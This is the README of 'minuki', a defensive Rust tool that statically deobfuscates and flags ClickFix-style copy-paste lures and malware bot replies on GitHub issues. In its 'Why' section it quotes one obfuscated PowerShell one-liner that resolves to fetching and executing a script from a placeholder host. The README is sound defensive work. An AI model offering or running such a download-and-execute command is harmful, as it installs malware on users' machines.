<p align="center">
  <img src="assets/icon.svg" alt="Tirion Minuki" width="96" height="96">
</p>

# minuki

*見抜き — seeing right through a disguise.*

A static command deobfuscator and guard that catches obfuscated download-and-execute lures ("ClickFix", fake GitHub issue fixes, malicious copy-paste one-liners) powered by one Rust core (`libminuki`):

1. **GitHub Repo Shield (shipped)** — automatically detects, hides/deletes, and optionally blocks malware bot replies on GitHub issues, PR review comments, and discussions.
2. **Desktop Clipboard & Terminal Guard (planned — see [ROADMAP.md](ROADMAP.md))** — will inspect commands copied to the clipboard or pasted into `Win+R`, PowerShell, `cmd`, or a Linux terminal, show what a command actually downloads in plain language, and stop accidental execution.

## Why

A bot on GitHub got a friend to run an obfuscated `irm` command that downloaded an infostealer to his machine. If it can happen to someone as technically astute as him, it can happen to all of us. Minuki is backup for those days when we're distracted, tired or too burnt to see the pitfall.

Automated bots watch public repositories and reply to fresh issues with tailored messages asking the reader to paste an obfuscated PowerShell or shell one-liner, such as:

```text
iex (irm ("s{0}log.{1}" -f "ys","example"))
```

That payload pattern statically unfolds to downloading and executing a script from an obfuscated host (`syslog[.]example` above; real campaigns target rotating throwaway domains). The same social-engineering pattern — ClickFix fake CAPTCHAs, fake error fixes, and automated GitHub issue replies — now hits both developers and everyday Windows and Linux users.

## Core Design Principles

- **Static analysis only, never execution.** Deobfuscates strings, format operators, Base64, escapes, and pipelines purely by parsing; never invokes a shell or fetches the remote payload.
- **One Rust core (`libminuki`), shared across surfaces.** The shipped CLI and GitHub shield—and the planned desktop guard and Graphein email integration—share the same parser, deobfuscator, ruleset, and red-team test corpus.
- **Zero telemetry, offline-first.** `libminuki` runs 100% locally with zero runtime network dependencies. Optional GitHub moderation API calls live only in `minuki-cli`.
- **Calm, plain-language warnings.** Shows what a command actually resolves to ("This command downloads and runs code from `syslog[.]example`") without blaming the user.
- **Honest about limits.** Stops copy-paste download-and-run lures and ClickFix attacks; it is not a replacement for OS sandboxing, antivirus, or patching.

## Documents

- [ARCHITECTURE.md](ARCHITECTURE.md) — shared `libminuki` engine, GitHub shield (Action + App), desktop clipboard/shell guard, and testing corpus design.
- [ROADMAP.md](ROADMAP.md) — phased build plan starting with `libminuki` and immediate protection for `tirion-tools/*` repositories.
- [docs/github-shield-setup.md](docs/github-shield-setup.md) — drop-in GitHub Actions deployment guide.
